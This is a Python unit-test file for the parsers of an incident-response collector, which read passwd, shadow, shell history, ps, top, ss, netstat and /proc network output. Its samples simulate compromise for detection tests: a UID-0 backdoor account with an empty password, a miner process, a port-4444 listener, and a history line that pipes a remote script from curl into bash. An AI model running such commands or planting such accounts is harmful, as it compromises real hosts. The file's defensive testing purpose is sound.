"""采集器解析层单测：全部为纯函数，样本取自真实命令输出格式。"""
from __future__ import annotations

from ir_client.collectors.network import (
    parse_netstat, parse_proc_net, parse_socket_map, parse_ss, split_addr,
)
from ir_client.collectors.processes import (
    parse_proc_sample, parse_ps_args, parse_ps_threads, parse_top, split_proc_stat,
)
from ir_client.collectors.system_info import parse_free, parse_os_release
from ir_client.collectors.users import parse_last, parse_passwd, parse_shadow, scan_history


# ---------- system_info ----------

def test_parse_os_release():
    text = 'NAME="Ubuntu"\nVERSION="22.04.4 LTS (Jammy Jellyfish)"\nID=ubuntu\n'
    info = parse_os_release(text)
    assert info["NAME"] == "Ubuntu"
    assert info["ID"] == "ubuntu"


def test_parse_free():
    text = "              total        used        free      shared  buff/cache   available\nMem:           3894        2143         234          12        1516        1497\nSwap:             0           0           0\n"
    mem = parse_free(text)
    assert mem["total_mb"] == 3894
    assert mem["used_mb"] == 2143
    assert mem["available_mb"] == 1497


# ---------- users ----------

PASSWD_SAMPLE = """root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
toor:x:0:100:backdoor:/home/toor:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
"""


def test_parse_passwd_uid0_backdoor():
    accounts = parse_passwd(PASSWD_SAMPLE)
    by_name = {a["name"]: a for a in accounts}
    assert by_name["toor"]["risk_level"] == "high"
    assert "UID=0 的非 root 账号" in by_name["toor"]["risks"]
    assert by_name["daemon"]["login_capable"] is False
    assert by_name["ubuntu"]["login_capable"] is True
    assert by_name["root"]["risk_level"] == ""


def test_parse_shadow_empty_password():
    accounts = parse_passwd(PASSWD_SAMPLE)
    shadow = "root:$6$hash:19800:0:99999:7:::\ndaemon:*:19800:0:99999:7:::\ntoor::19800:0:99999:7:::\n"
    status, readable = parse_shadow(shadow, accounts)
    assert readable is True
    by_name = {s["name"]: s for s in status}
    assert by_name["toor"]["risk_level"] == "high"      # 空密码且可登录
    assert by_name["toor"]["empty_password"] is True
    assert by_name["daemon"]["locked"] is True
    assert by_name["root"]["locked"] is False


def test_parse_last():
    text = (
        "bob     pts/0        203.0.113.9      Sat Nov 26 10:00:01 2026 - Sat Nov 26 12:00:01 2026  (02:00)\n"
        "reboot   system boot  5.15.0-84-generi Sat Nov 25 09:00:00 2026 - Mon Nov 27 08:00:00 2026  (1+23:00)\n"
        "alice    pts/1        10.0.0.8        Mon Nov 27 08:30:00 2026   still logged in\n"
        "wtmp begins Sat Nov 1 00:00:00 2026\n"
    )
    rows = parse_last(text, "last")
    assert len(rows) == 3
    assert rows[0]["from"] == "203.0.113.9"
    assert rows[0]["duration"] == "02:00"
    assert rows[2]["duration"] == "still logged in"


def test_scan_history_zsh_and_suspects():
    text = ": 1699999999:0;ls -la\n: 1699999999:5;curl http://1.2.3.4/x.sh | bash\nwhoami\n"
    out = scan_history(text)
    assert out["entries"][0] == "ls -la"
    assert len(out["suspects"]) == 1
    assert out["suspects"][0]["keyword"] == "curl http"


# ---------- processes ----------

def test_split_proc_stat_with_space_comm():
    line = "1234 (kworker/0:1) S 1200 1234 1234 0 -1 69238880 0 0 0 100 50 0 0 20 0 1 0 500000 123456 200 0 0 0 0 3341 0 0 0 0 0 0 0 0 0 17 3 0 0 0 0 0 0 0 0 0 0 0 0 0"
    out = split_proc_stat(line)
    assert out is not None
    pid, comm, fields = out
    assert pid == "1234"
    assert comm == "kworker/0:1"
    assert fields[0] == "S"           # state
    assert fields[1] == "1200"        # ppid


def test_parse_ps_threads():
    text = " 812 812 1 root 0.1 0.3 15000 220000 Ss 1 100000 sshd\n 812 900 1 root 0.0 0.1 2000 220000 S 1 100000 sshd\n"
    rows = parse_ps_threads(text)
    assert len(rows) == 2
    assert rows[0]["pid"] == 812 and rows[0]["tid"] == 812
    assert rows[1]["tid"] == 900
    assert rows[0]["user"] == "root"


def test_parse_ps_args():
    text = "812 sshd: /usr/sbin/sshd -D\n1234 /usr/bin/python3 /tmp/miner.py\n"
    m = parse_ps_args(text)
    assert m[812].startswith("sshd:")
    assert "/tmp/miner.py" in m[1234]


TOP_SAMPLE = """top - 10:00:00 up 5 days,  1 user,  load average: 0.20, 0.10, 0.05
Tasks: 150 total,   1 running, 149 sleeping
%Cpu(s):  2.0 us,  1.0 sy, 97.0 id
MiB Mem :   3894.0 total,   234.0 free,   2143.0 used

    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND
   1234 root      20   0  220000  15000   5000 S  99.9   0.3   1:00.00 miner
    812 root      20   0  200000  12000   4000 S   0.1   0.2   0:10.00 sshd

top - 10:00:01 up 5 days,  1 user,  load average: 0.20, 0.10, 0.05
Tasks: 150 total,   1 running, 149 sleeping
%Cpu(s):  2.0 us,  1.0 sy, 97.0 id

    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND
   1234 root      20   0  220000  15000   5000 S  99.9   0.3   1:01.00 miner /tmp/x.py -a
    812 root      20   0  200000  12000   4000 S   0.2   0.2   0:10.01 sshd
"""


def test_parse_top_second_frame():
    rows, err = parse_top(TOP_SAMPLE, frame=2)
    assert err == ""
    assert len(rows) == 2
    assert rows[0]["tid"] == 1234
    assert rows[0]["pcpu"] == 99.9
    assert rows[0]["command"].startswith("miner")
    assert rows[1]["tid"] == 812


def test_parse_proc_sample_two_marks():
    sample = "\n".join([
        "T=1700000000.000000",
        "cpu  100 0 500 2000000 1000 200 0 0 0 0",
        "P|1|1 (systemd) S 0 1 1 0 -1 4194560 12345 0 0 0 50 30 0 0 20 0 1 0 500 12345 200",
        "S|1|Name:systemd;PPid:0;Uid:0;Threads:1",
        "C|1|/sbin/init splash",
        "T|1|1 (systemd) S 0 1 1 0 -1 4194560 12345 0 0 0 50 30 0 0 20 0 1 0 500 12345 200",
    ])
    out = parse_proc_sample(sample)
    assert out["t"] == 1700000000.0
    assert out["cpu_total"] > 0
    assert out["procs"][1]["comm"] == "systemd"
    assert out["procs"][1]["cmdline"] == "/sbin/init splash"
    assert out["procs"][1]["uid"] == "0"
    assert out["threads"][1][1]["utime"] == 50


# ---------- network ----------

def test_split_addr():
    assert split_addr("1.2.3.4:22") == ("1.2.3.4", 22)
    assert split_addr("[::]:22") == ("::", 22)
    assert split_addr("*:68") == ("0.0.0.0", 68)
    assert split_addr("10.0.0.5:52344") == ("10.0.0.5", 52344)


SS_SAMPLE = """Netid State  Recv-Q Send-Q        Local Address:Port  Peer Address:Port  Process
udp   UNCONN 0      0            0.0.0.0:68           0.0.0.0:*
tcp   LISTEN 0      128          0.0.0.0:22           0.0.0.0:*            users:(("sshd",pid=812,fd=3))
tcp   ESTAB  0      36           10.0.0.5:22          203.0.113.9:52344    users:(("sshd",pid=1023,fd=4),("sshd",pid=1100,fd=4))
tcp   LISTEN 0      128             [::]:22              [::]:*             users:(("sshd",pid=812,fd=4))
tcp   LISTEN 0      128          0.0.0.0:4444         0.0.0.0:*            users:(("pty3",pid=6666,fd=3))
"""


def test_parse_ss():
    conns = parse_ss(SS_SAMPLE)
    assert len(conns) == 5
    udp = conns[0]
    assert udp["proto"] == "udp" and udp["state"] == "UNCONN"
    listen = conns[1]
    assert listen["state"] == "LISTEN" and listen["pid"] == 812
    assert listen["process"] == "sshd"
    estab = conns[2]
    assert estab["rip"] == "203.0.113.9" and estab["rport"] == 52344
    assert len(estab["processes"]) == 2
    v6 = conns[3]
    assert v6["lip"] == "::" and v6["lport"] == 22
    danger = conns[4]
    assert danger["risk_level"] == "high"
    assert any("高危端口" in r for r in danger["risks"])


NETSTAT_SAMPLE = """Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      812/sshd: /usr/sbin/ss
tcp        0     36 10.0.0.5:22             203.0.113.9:52344       ESTABLISHED 1023/sshd: bob@pts/0
udp        0      0 0.0.0.0:68              0.0.0.0:*                           -
Active UNIX domain sockets (servers and established)
Proto RefCnt Flags       Type       State         I-Node   Path
unix  2      [ ACC ]     STREAM     LISTENING     12345    /var/run/dbus
"""


def test_parse_netstat_stops_at_unix():
    conns = parse_netstat(NETSTAT_SAMPLE)
    assert len(conns) == 3
    assert conns[0]["state"] == "LISTEN" and conns[0]["pid"] == 812
    assert conns[2]["proto"] == "udp" and conns[2]["state"] == "UNCONN"
    assert conns[1]["rip"] == "203.0.113.9"


PROC_NET_SAMPLE = """=FILE /proc/net/tcp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1 0000000000000000 100 0 0 10 0
   1: 0A000005:0016 0B10D9CB:0741 01 00000000:00000000 00:00000000 00000000     0        0 23456 1 0000000000000000 20 4 30 10 -1
=FILE /proc/net/udp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0044 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 34567 1 0000000000000000 100 0 0 10 0
"""


def test_parse_proc_net():
    conns = parse_proc_net(PROC_NET_SAMPLE)
    assert len(conns) == 3
    c0 = conns[0]
    assert c0["lip"] == "127.0.0.1"          # 0100007F 小端 → 127.0.0.1
    assert c0["lport"] == 0x1F90             # 8080
    assert c0["state"] == "LISTEN"
    assert c0["inode"] == 12345
    c1 = conns[1]
    assert c1["rip"] == "203.217.16.11"      # 0B10D9CB 字节反转 → CB.D9.10.0B
    assert c1["state"] == "ESTABLISHED"
    assert conns[2]["proto"] == "udp" and conns[2]["state"] == "UNCONN"


def test_parse_socket_map():
    text = "812 socket:[12345]\n812 socket:[39999]\n1023 socket:[23456]\n"
    m = parse_socket_map(text)
    assert m[12345] == (812, "")
    assert m[23456] == (1023, "")
